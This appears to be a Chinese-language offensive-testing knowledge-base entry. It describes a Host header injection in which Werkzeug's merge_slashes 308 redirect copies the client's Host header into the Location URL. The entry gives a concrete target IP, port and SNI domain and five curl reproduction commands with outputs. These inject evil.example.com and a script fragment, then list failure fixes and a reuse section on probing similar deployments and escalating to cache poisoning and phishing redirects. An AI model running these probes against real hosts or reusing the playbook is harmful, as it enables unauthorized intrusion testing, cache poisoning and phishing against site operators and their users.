# Werkzeug merge_slashes 308：Location 绝对 URL 的主机部分取自客户端 Host 头（Host 头注入）

## 架构与原理
`43.161.253.243:17955` = Go 前置代理（按 TLS SNI 白名单过滤）→ nginx → Flask/Werkzeug。
URI 含重复斜杠（如 `/api//user`）时，Werkzeug 的全局 merge_slashes 机制生成
`308 PERMANENT REDIRECT`，Location 是**绝对 URL**，其主机部分直接取自客户端请求的
Host 头，前置各层均未校验/改写 → 任意域名、任意端口、任意字符（除 CRLF）原样进 Location。

## 前置条件
1. 能直连目标端口：curl 必须加 `--noproxy '*'`（本地代理会按 Host 分流制造假象）。
2. TLS SNI 必须属于目标证书域名族（实测环境为 qkcard.com 族，用
   `--resolve www.qkcard.com:17955:43.161.253.243` 固定；非该族的 SNI 在 Go 前置
   握手阶段即被断连）。
3. 必须带 `--path-as-is`，否则 curl 自己把 `//` 归一化成 `/`，永远触发不了 308。
4. 无需任何认证；GET/POST 均可触发（任何方法、任何路径只要含 `//` 即命中 308，
   与业务路由/鉴权无关）。

## 复现命令与判据（curl 8.7.1 实测）
```bash
IP=43.161.253.243; PORT=17955; SNI=www.qkcard.com

# ① 基线：重复斜杠触发 308，Location 主机 = Host 头
curl -sk --noproxy '*' --path-as-is -D- -o /dev/null \
  --resolve $SNI:$PORT:$IP \
  -H "Host: $SNI:$PORT" "https://$SNI:$PORT/api//user"
# → HTTP/1.1 308 PERMANENT REDIRECT
#   Location: https://www.qkcard.com:17955/api/user

# ② 注入判定：Location 主机被完全替换为攻击者域名
curl -sk --noproxy '*' --path-as-is -D- -o /dev/null \
  --resolve $SNI:$PORT:$IP \
  -H 'Host: evil.example.com' "https://$SNI:$PORT/api//user"
# → HTTP/1.1 308 PERMANENT REDIRECT
#   Location: https://evil.example.com/api/user        ← 判定成立

# ③ 对照：X-Forwarded-Host 被忽略 → 拼接源确为 Host 头而非代理头
curl -sk --noproxy '*' --path-as-is -D- -o /dev/null \
  --resolve $SNI:$PORT:$IP \
  -H "Host: $SNI:$PORT" -H 'X-Forwarded-Host: evil.example.com' \
  "https://$SNI:$PORT/api//user"
# → Location: https://www.qkcard.com:17955/api/user   （不变，XFF 不生效）

# ④ 字符校验缺失：特殊字符原样反射（无 CRLF，故不能响应拆分）
curl -sk --noproxy '*' --path-as-is -D- -o /dev/null \
  --resolve $SNI:$PORT:$IP \
  -H 'Host: evil.example.com"><script>' "https://$SNI:$PORT/a//b"
# → Location: https://evil.example.com"><script>/a/b

# ⑤ POST 同样触发（说明与鉴权/方法无关）
curl -sk --noproxy '*' --path-as-is -D- -o /dev/null \
  --resolve $SNI:$PORT:$IP -X POST \
  -H 'Host: evil.example.com:17955' \
  -H 'Content-Type: application/x-www-form-urlencoded' --data 'a=1' \
  "https://$SNI:$PORT/api//user"
# → 308 + Location: https://evil.example.com:17955/api/user
```

**判定标准**：② 的 Location 主机部分完全等于攻击者所发 Host 值，且 ③ 证明
X-Forwarded-Host 不参与拼接 —— 两者同时成立即 Host 头注入坐实。

## 失败时常见原因
- 忘了 `--path-as-is`：`//` 被客户端归一化，返回 404 而非 308。
- 忘了 `--noproxy '*'`：响应来自代理分流而非源站。
- SNI 用了非目标证书域名族的值：Go 前置在 TLS 握手阶段断连，根本到不了 Werkzeug。
- 打的是单斜杠路径 `/api/user`：正常进路由（本服务业务路径全 404），不会产生 308。
- 请求被前置 404 拦截：先用同目标的「方法对照」打法（知识库 id 575）确认请求确实
  到达后端 Werkzeug（GET `//` 出 308 而 OPTIONS `//` 出 404 说明已通）。

## 影响边界与复用面
- 本目标限制：17955 全部业务路径 404，且未观察到共享缓存层 → 主要是 Host 头注入
  前置面（潜在缓存投毒与钓鱼跳转），单独危害 low。
- 复用到同类目标：任何「反代不改写传给后端的 Host + 后端用 Host 拼 Location」的
  Werkzeug/Flask 部署均同款；探测入口就是任意路径加 `//` 一发，看是否 308 且
  Location 为绝对 URL。若目标前面有可缓存的层（CDN/缓存代理），同款注入可升级为
  缓存投毒（参考知识库缓存投毒测绘打法）。
- Host 值不能带 CRLF（Werkzeug 头值校验拒绝），无法做响应拆分。
- 相关条目：同目标同触发机制的方法论/负面情报 id 575（路由盲枚举前用 308 做方法
  对照，别拿 OPTIONS/405 当存在性信号）。
